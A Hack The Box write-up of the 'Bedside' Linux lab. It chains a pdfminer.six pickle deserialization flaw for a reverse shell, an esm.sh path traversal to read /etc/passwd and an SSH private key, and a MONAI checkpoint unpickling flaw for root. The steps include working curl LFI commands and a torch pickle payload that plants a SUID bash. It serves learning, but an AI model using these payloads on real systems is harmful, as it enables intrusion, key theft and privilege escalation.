---
layout: post
type: writeup
title: "Bedside [HTB]"
tab_title: "Bedside Wr1teup"
permalink: /writeups/htb/bedside
icon: /writeups/htb/bedside/images/lab-icon.png
difficulty: medium
os: Linux
link: https://app.hackthebox.com/machines/Bedside
review: "This is a medium-level Linux host containing a bunch of interesting challenges. The foothold was obtained due to a vulnerability in the processing of cmap entities in pdfminer.six (CVE-2025-64512), which gave us a shell inside a Docker container. The container had access to a web app based on esm.sh that was affected by a file inclusion vulnerability (CVE-2025-59341). This allowed us to read the developer user's private key and use it to ssh into the target. Privilege escalation was achieved due to the vulnerable usage of a checkpoint object in the MONAI Python library."
back_links:
    - name: "~/writeups/htb"
      url: /writeups/htb
    - name: '~/writeups'
      url: /writeups
date: 26.12.05
---


<h2 class="highlight_h2">Attack Path</h2>

<div class="path">
    <div class="node">Rec0n</div>
    <div class="node">V1rtuaL H0$t di$c0Very -> research.bedside.htb</div>
    <div class="node">CVE-2025-64512 -> RCE via pdfminer.six</div>
    <div class="node">Sh3l1 1ns1de doCk3r C0nt@in3R</div>
    <div class="node">D1scov3R esm.sh s3rv1ce on TCP port 3000</div>
    <div class="node">CVE-2025-59341 -> developer's SSH pr1vate K3y</div>
    <div class="node">SSH @cce$s as developer -> sudo p3rm1ssions</div>
    <div class="node">Uns4fe Checkp0iNt des3ri@l1za1ion -> root</div>
</div>

---

<h2 class="highlight_h2">~$ R3conna1ss@nce</h2>

As usual, let's start with port scanning:
```bash
nmap $IP -p- -sC -sV --min-rate 5000 -oN nmap.scan
```

```bash
PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open     http    Apache httpd 2.4.68
|_http-server-header: Apache/2.4.68 (Debian)
|_http-title: Did not follow redirect to http://bedside.htb/
3000/tcp filtered ppp
```

| PORT | Description        | 
| --- | --- |
| 22/tcp         | SSH |
| 80/tcp         | Web, redirects to http://bedside.htb |
| 3000/tcp         | ??? |

---

<h2 class="highlight_h2">~$ B3dS1d3.HTB</h2>


This is a simple landing page. I tried to perform directory and file enumeration using <span class="highlight_tools">feroxbuster</span>, but it didn't reveal anything interesting.


![alt text](images/web-1.png)



Let's see if there are any additional virtual hosts using <span class="highlight_tools">ffuf</span>:

```bash
ffuf -u http://bedside.htb/ -w ~/Tools/seclists/Web-Content/raft-large-words.txt -H "Host: FUZZ.bedside.htb" -ac
```

One subdomain was discovered: <span class="highlight_link">research.bedside.htb</span>.

<span class="highlight_info">[+] research.bedside.htb</span>

<h2 class="highlight_h2">~$ R3$e@rch.B3dS1d3.HTB</h2>


The following domain contains a file upload form.

![alt text](images/web-2.png)

The web application uses a whitelist of allowed file extensions: <span class="highlight_">png</span>, <span class="highlight_">jpg</span>, <span class="highlight_">jpeg</span>, <span class="highlight_">bmp</span>, <span class="highlight_">tiff</span>, and <span class="highlight_">pdf</span>.


I tried uploading a test PDF file.

The server response revealed which technology was being used: <span class="highlight_s">X-Powered-By: pdfminer.six</span>.

![alt text](images/header-web.png)

<span class="highlight_info">[*] pdfminer.six</span>

There was also another useful piece of information revealed when a MIME type mismatch was triggered:

```html
MIME type mismatch. Unable to upload file to destination /var/www/research.bedside.htb/uploads
```

<span class="highlight_info">[*] /var/www/research.bedside.htb/uploads</span>

~> Official pdfminer.six repo: <span class="highlight_link">[L1nk](https://github.com/pdfminer/pdfminer.six)</span>


One more detail caught my attention: <span class="highlight_s">...some formats may be converted to standardized formats...</span>. Just let's keep this in mind.

<h2 class="highlight_h2">~$ CVE-2025-64512</h2>

<span class="highlight_term">pdfminer.six provides a tool called pdf2txt.py, which is used to convert PDF files into plain text.</span>

~> L1nK: <span class="highlight_link">[CVE-2025-64512](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp)</span>

All versions before 20251107 are affected.

The vulnerable code can be found <span class="highlight_link">[here](https://github.com/pdfminer/pdfminer.six/blob/20251229/pdfminer/cmapdb.py#L226C5-L247C1)</span>.

```python
@classmethod
def _load_data(cls, name: str) -> Any:
    name = name.replace("\0", "")
    filename = f"{name}.pickle.gz"  # [ .pickle.gz ext automatically added ] 
    log.debug("loading: %r", name) 
    cmap_paths = (
        os.environ.get("CMAP_PATH", "/usr/share/pdfminer/"),
        os.path.join(os.path.dirname(__file__), "cmap"),
    ) 
    for directory in cmap_paths:
        path = os.path.join(directory, filename) # the second arg - is an absolute path pointed to uploads dir
        # Resolve paths to prevent directory traversal
        resolved_path = os.path.realpath(path)
        resolved_directory = os.path.realpath(directory)
        # Check if resolved path is within the intended directory
        if not resolved_path.startswith(resolved_directory + os.sep):
            continue
        if os.path.exists(resolved_path):
            with gzip.open(resolved_path) as gzfile:
                return type(str(name), (), pickle.loads(gzfile.read()))  # !!!!! RCE !!!!!
    raise CMapDB.CMapNotFound(name)
```

<span class="highlight_cve">CVE-2025-64512</span> is a vulnerability chain combining path traversal and unsafe deserialization.

When the cmap name from the pdf's <span class="highlight_">/Encoding</span> entry is passed directly to `os.path.join()`, the first argument is discarded because the second argument starts with a leading slash.

Unsafe deserialization occurs when the resulting path points to a crafted malicious <span class="highlight_">.pickle.gz</span> file.

I wrote a PoC specifically for this lab -> <span class="highlight_link">[f00tho1d.py](https://github.com/netgl1tch/htb-sCr1p1s-4rcHiv3/blob/master/bedside/f00tho1d.py)</span>

It generates two required files (without saving them): a <span class="highlight_">pdf</span> and a <span class="highlight_">pickle.gz</span> file, and uploads them to the target. Only two arguments are required: the IP address and port of the listener running on your host.

Let's get a shell:
```bash
python f00tho1d.py --ev2l-host <IP> --ev1l-port <PORT>
```

![alt text](images/foothold.png)

<h2 class="highlight_h2">~$ W3're_1n$id3_D0cK3r</h2>

The shell was obtained as the <span class="highlight_username">datawrangler</span> user.

There is a <span class="highlight_filename">.dockerenv</span> file inside the  <span class="highlight_dir">/</span> directory: 
```bash
datawrangler@data-wrangler:/$ ls -al  /        
total 72
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 .
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 ..
-rwxr-xr-x   1 root         root       0 Nov 11  2025 .dockerenv
```

This indicates that we are inside a docker container.

I tried to get info about listening ports and network configuration, but these attempts failed because the required commands simply do not exist in this environment.

While transferring <span class="highlight_tools">ligolo-agent</span> to the <span class="highlight_dir">/tmp</span> directory, I stumbled upon a <span class="highlight_filename">portscan.sh</span> script that scans tcp ports from 1 to 5000. Running it revealed an additional open port that was previously inaccessible but was marked as filtered by <span class="highlight_tools">nmap</span> ~> <span class="highlight_">3000/tcp</span>:

![alt text](images/portscansh.png)


<!-- ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~ -->

<h2 class="highlight_h2">~$ esm.sh && CVE-2025-59341</h2>


<span class="highlight_term">esm.sh is a no-build CDN that serves npm packages as native ES modules that can be easily imported into a browser.</span>

![alt text](images/esmsh_consolelog.png)


Official repo -> <span class="highlight_link">[L1nk](https://github.com/esm-dev/esm.sh)</span>

In the Security tab, I found an interesting <span class="highlight_vuln">LFI</span> vulnerability described in one of the earlier security advisories: <span class="highlight_link">[L1nK (CVE-2025-59341)](https://github.com/esm-dev/esm.sh/security/advisories/GHSA-49pv-gwxp-532r)</span>

I tried to reproduce the steps described in the advisory, and it worked.

```bash
curl --path-as-is 'http://240.0.0.1:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

![alt text](images/lfi-esmsh-1.png)

<span class="highlight_filename">/etc/passwd</span> revealed several existing users:
```bash
root:x:0:0:root:/root:/bin/bash
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

the <span class="highlight_filename">/proc/self/environ</span> file indicates that  the current process is running as <span class="highlight_username">developer</span> on the <span class="highlight_computer">bedside</span> host.

Let's try to read the <span class="highlight_filename">/home/developer/user.txt</span>: 

```bash
curl --path-as-is "$URL/home/developer/user.txt"
```

<span class="highlight_info">[+] /home/developer/user.txt</span>

At this point, I decided to check whether developer had any ssh keys. 

id_ed25519 does not exists, but id_rsa does.
![alt text](images/lfi-esmsh-2.png)

```bash
curl --path-as-is "$URL/home/developer/.ssh/id_rsa" > id_rsa && chmod 600 id_rsa
```

Let's ssh to the target:
```bash
ssh developer@bedside.htb -i id_rsa
```

<h2 class="highlight_h2">~$ bedside_trainer.py_0v3rV1eW</h2>

what about sudo?

```bash
sudo -l
```
![alt text](images/sudol.png)

sudo is ok.

The <span class="highlight_username">developer</span> can run <span class="highlight_filename">bedside_trainer.py</span> script as <span class="highlight_username">root</span> without a password:

```bash
User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

---

This program is a beta-version of an ML trainer based on <span class="highlight_">PyTorch</span> & <span class="highlight_">MONAI</span>.

<span class="highlight_term">MONAI stands for Medical Open Network for AI. It is an open framework that based on PyTorch & designed for deep learning in medical imaging.</span>

According to the notes, we should pay attention to the data flow and the fact that the script is configured to process only images.

I will not explain every detail of the following code. The full version of script can be found [here](#bedside-trainerpy-full). 

Data go this way : <span class="highlight_">/staging</span> -> <span class="highlight_">/processed</span> -> <span class="highlight_">dataloader</span> -> <span class="highlight_">model</span>.

<span class="highlight_note">Briefly, the main risk here -> anyone who can place a crafted checkpoint file in <span class="highlight_dir">/datastore/checkpoints</span> may potentially execute arbitrary code when the training script loads it. Since <span class="highlight_username">developer</span> can run this script as root -> this creates a privilege escalation vector.</span>

There is a vulnerable code fragment with <span class="highlight_">CheckpointLoader</span>. It is used to resume interrupted training at the place where it left. 

```python
# --------------------------
# Checkpoint loading (MONAI-compatible callable form)
# --------------------------
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
start_epoch = 0
if latest_ckpt:
    logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
    loader = CheckpointLoader(
        load_path=str(latest_ckpt),
        load_dict={"model": model, "optimizer": optimizer},
        map_location=DEVICE
    )
    #.....
    engine = MockEngine()
    loader(engine)  # invoke the handler directly 
```

Looking at the source code of <span class="highlight_">CheckLoader</span> (<span class="highlight_link">[l1nk](https://github.com/Project-MONAI/MONAI/blob/1.5.0/monai/handlers/checkpoint_loader.py#L125)</span>, btw `pip list` shows that  MONAI 1.5.0 is installed on the machine), we can see the following line inside its  `__call__` method:

```python
checkpoint = torch.load(self.load_path, map_location=self.map_location, weights_only=False)
```

The `torch.load` method is <span class="highlight_link">[documented here](https://docs.pytorch.org/docs/2.15/generated/torch.load.html)</span>. I used the documentation for a stable version available at the time of writing. There is a warning about unpickling. The `pip list` command actually shos that <span class="highlight_">PyTorch</span> 2.5 is installed.

The most dangerous part of <span class="highlight_">Checkloader</span> is the `weights_only=False` argument -> it means that the restricted unpickler is not used, allowing arbitrary code execution during deserialization. <span class="highlight_">[L1nk](https://docs.pytorch.org/docs/2.15/notes/serialization.html#weights-only-security)</span>

This fix was introduced in <span class="highlight_link">[MONAI 1.5.1](https://github.com/Project-MONAI/MONAI/blob/1.5.1/monai/handlers/checkpoint_loader.py#L125)</span>

This vuln is tracked as <span class="highlight_link">[CVE-2025-58756](https://github.com/advisories/GHSA-6vm5-6jv9-rjpj)</span>.

<h2 class="highlight_h2">~> Pr1vE$c</h2>

The <span class="highlight_dir">/datastore/*</span> is owned by the <span class="highlight_username">datawrangler</span> user.

ev1l P4yl0@d:
```python
import torch 
import os

class Ev1lPayload():
    def __reduce__(self):
        return (os.system, ('cp /bin/bash /var/tmp/.rb4sh && chmod u+s /var/tmp/.rb4sh',))

chckpnt_file = "/tmp/ev1l.pt"

ev1l_chckpnt = {"model_state_dict": Ev1lPayload(), "optimizer_state_dict": {}, "epoch": 10}

torch.save(ev1l_chckpnt, chckpnt_file)
```

<span class="highlight_note">The system command in the  payload uses <span class="highlight_dir">/var/tmp</span> as the destination directory for the SUID bash binary. Initially, I tried using <span class="highlight_dir">/tmp</span> dirictory, but it didn't work -> the reason becomes clear when running the following command:
</span>

```bash
findmnt -T /tmp -o TARGET,OPTIONS
```
<span class="highlight_note">
Output:
</span>

```bash
TARGET OPTIONS
/tmp   rw,nosuid,nodev,nr_inodes=1048576,inode64
```
<span class="highlight_note">
nosuid indicates that SUID/SGID bits and files capabilities are ignored.
</span>

Let's continue =)

Next, I transfered the script to the target:
```bash
scp -i id_rsa  ./ev1l.py developer@bedside.htb:/tmp/ev1l.py
```

Let's run it:
![alt text](images/ev1l-pt.png)

Next, the generated `.pt` file needs to be transfered to <span class="highlight_dir">/datastore/checkpoints</span> . I did this by starting a python http server and downloading file from the <span class="highlight_username">datawrangler</span> shell.

Also It needed to clean up the datastore's subdirs by removing `.txt` files:
```bash
find . -type f -name "*.txt" -delete 
```

Finally, an image was placed in <span class="highlight_dir">/datastore/staging</span>.

Next, It's time to run the script:
```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

This script returned an error:
![alt text](images/error.png)


At this point, the SUID bash binary file was created in <span class="highlight_dir">/var/tmp/</span>. Thus, root access was obtained.

```bash
/var/tmp/.rb4sh -p
```

![alt text](images/root.png)

<span class="highlight_info">[+] root.txt</span>

## Appendix

### bedside-trainer.py (Full)

```python
#!/usr/bin/env python3
"""
Bedside Clinic - MONAI trainer (v0.1.0-beta)

This software is an internal beta release intended for use by company staff and developers
for testing, experimentation, and development purposes only.

Key points:

- Staff must **exercise caution** and ensure proper backups of any data used with this tool.
- This tool should **not be used for clinical decision-making** or in patient care.
- Further development, testing, and validation are required before any production deployment.

Usage:
    python bedside_trainer.py [--epochs N] [--batch-size N] [--lr LR] [--scanner /dev/usbscanner0]

Notes:
- Root access is required if specifying a hardware scanner.
- RAW_DIR is currently a placeholder for future integration. Preprocessing features will be added in the future to handle more complex files (DICOM, NIfTI, etc.)
- Current data flow is as follows: [staging/] > [processed/] > (DataLoader) > model
- Script is currently fully functional with image files (jpeg, png, etc.). Refer to allowed extensions for supported types. 

"""

import os
import sys
import shutil
import argparse
from pathlib import Path
from datetime import datetime
import logging
import warnings
import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.tensorboard import SummaryWriter
from torch.utils.data import DataLoader

# MONAI imports
warnings.filterwarnings("ignore", category=FutureWarning)
from monai.data import Dataset, CacheDataset
from monai.transforms import (
    Compose, LoadImaged, EnsureChannelFirstd, ScaleIntensityd,
    RandSpatialCropd, ToTensord, EnsureTyped, ResizeWithPadOrCropd
)
from monai.handlers import CheckpointLoader  # <-- Correct import

# --------------------------
# Datastore paths
# --------------------------
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"

for d in (CHECKPOINT_DIR, LOGS_DIR, MODELS_DIR, PROCESSED_DIR, RAW_DIR, STAGING_DIR):
    d.mkdir(parents=True, exist_ok=True)

# --------------------------
# Logging setup
# --------------------------
log_file = LOGS_DIR / f"training_{datetime.now().strftime('%Y%m%d-%H%M%S')}.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

# --------------------------
# File types
# --------------------------
ALLOWED_EXTS = {
    "jpeg", "jpg", "png", "bmp", "tiff", "tif",
    "gif", "dcm", "ima", "mhd", "raw", "nrrd",
    "nii", "gz", "hdr", "img", "zip", "tar", "tar.gz", "7z",
    "pdf", "txt", "npy"
}

# --------------------------
# Device
# --------------------------
DEVICE = torch.device("cuda" if torch.cuda.is_available() else "cpu")

# --------------------------
# Utility functions
# --------------------------
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None

def is_nifti(p: Path):
    return p.suffix in (".nii", ".gz") and (p.name.endswith(".nii") or p.name.endswith(".nii.gz"))

def collect_processed_files(processed_dir: Path, limit=None):
    files = [p for p in processed_dir.glob("**/*") if p.is_file() and p.suffix.lower().lstrip(".") in ALLOWED_EXTS]
    if limit:
        files = files[:limit]
    return [{"image": str(p)} for p in files]

def conservative_promote_from_staging(staging_dir: Path, processed_dir: Path, max_files=100):
    promoted = 0
    for p in sorted(staging_dir.iterdir()):
        if promoted >= max_files:
            break
        if not p.is_file():
            continue
        ext = p.suffix.lower().lstrip(".")
        if ext in ALLOWED_EXTS:
            dest = processed_dir / p.name
            try:
                shutil.move(str(p), str(dest))
                promoted += 1
            except Exception as e:
                logger.warning(f"Failed to promote {p}: {e}")
    return promoted

def prepare_dataloader_from_processed(processed_dir: Path, batch_size: int):
    data = collect_processed_files(processed_dir)
    if not data:
        return None, 0

    contains_nifti = any(is_nifti(Path(d["image"])) for d in data)

    if contains_nifti:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            RandSpatialCropd(keys=["image"], roi_size=(64,64,64), random_size=False),
            EnsureTyped(keys=["image"])
        ])
        dataset = CacheDataset(data=data, transform=transforms, cache_rate=1.0, num_workers=1)
    else:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            ResizeWithPadOrCropd(keys=["image"], spatial_size=(64,64)),
            ToTensord(keys=["image"]),
            EnsureTyped(keys=["image"])
        ])
        dataset = Dataset(data=data, transform=transforms)

    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, num_workers=1)
    return dataloader, len(data)

def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="MONAI trainer with datastore integration")
    parser.add_argument("--epochs", "-e", type=int, default=50, help="Number of training epochs")
    parser.add_argument("--batch-size", "-b", type=int, default=4, help="Batch size")
    parser.add_argument("--lr", type=float, default=1e-3, help="Learning rate")
    parser.add_argument("--scanner", type=str, default=None, help="Hardware scanner device (requires root)")
    args = parser.parse_args()

    if args.scanner and os.geteuid() != 0:
        logger.error("Root access required to use a hardware scanner. Exiting.")
        sys.exit(1)

    NUM_EPOCHS = args.epochs
    BATCH_SIZE = args.batch_size
    LEARNING_RATE = args.lr
    SAVE_INTERVAL = 5

    logger.info(f"Device: {DEVICE}")

    dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
    if n_data == 0:
        promoted = conservative_promote_from_staging(STAGING_DIR, PROCESSED_DIR, max_files=200)
        if promoted:
            logger.info(f"Promoted {promoted} files from staging -> processed")
            dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
        else:
            logger.warning("No data available to train. Exiting.")
            return

    logger.info(f"Using {n_data} samples for training.")

    model = build_model(dataloader).to(DEVICE)
    optimizer = optim.Adam(model.parameters(), lr=LEARNING_RATE)
    loss_fn = nn.MSELoss()

    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

        # Minimal mock engine for MONAI handler compatibility
        class MockEngine:
            def __init__(self):
                self.state = type("State", (), {})()
                self.state.max_epochs = None
                self.state.epoch = 0

        engine = MockEngine()
        loader(engine)  # invoke the handler directly

        # Retrieve saved epoch if available
        if hasattr(engine.state, "epoch") and engine.state.epoch:
            start_epoch = engine.state.epoch
        elif hasattr(loader, "loaded_objects") and "epoch" in loader.loaded_objects:
            start_epoch = loader.loaded_objects["epoch"]

        logger.info(f"Resuming from epoch {start_epoch}")

    writer = SummaryWriter(log_dir=str(LOGS_DIR / datetime.now().strftime("%Y%m%d-%H%M%S")))

    # Training loop
    for epoch in range(start_epoch, NUM_EPOCHS):
        model.train()
        epoch_loss = 0.0
        for batch in dataloader:
            imgs = batch["image"].to(DEVICE)
            target = torch.zeros((imgs.shape[0], 1), device=DEVICE)

            optimizer.zero_grad()
            out = model(imgs)
            loss = loss_fn(out, target)
            loss.backward()
            optimizer.step()
            epoch_loss += float(loss.item())

        avg_loss = epoch_loss / max(1, len(dataloader))
        logger.info(f"[EPOCH {epoch+1}/{NUM_EPOCHS}] avg_loss: {avg_loss:.6f}")

        if (epoch + 1) % SAVE_INTERVAL == 0 or (epoch + 1) == NUM_EPOCHS:
            ckpt_payload = {
                "epoch": epoch + 1,
                "model": model.state_dict(),
                "optimizer": optimizer.state_dict()
            }
            ckpt_name = CHECKPOINT_DIR / f"checkpoint_epoch_{epoch+1}.pt"
            torch.save(ckpt_payload, ckpt_name)
            logger.info(f"Saved checkpoint: {ckpt_name}")

    # Save final model
    final_model_file = MODELS_DIR / f"final_model_{datetime.now().strftime('%Y%m%d-%H%M%S')}.pt"
    torch.save({"model": model.state_dict()}, final_model_file)
    logger.info(f"Saved final model: {final_model_file}")
    logger.info("Training completed.")
    writer.close()


if __name__ == "__main__":
    main()
```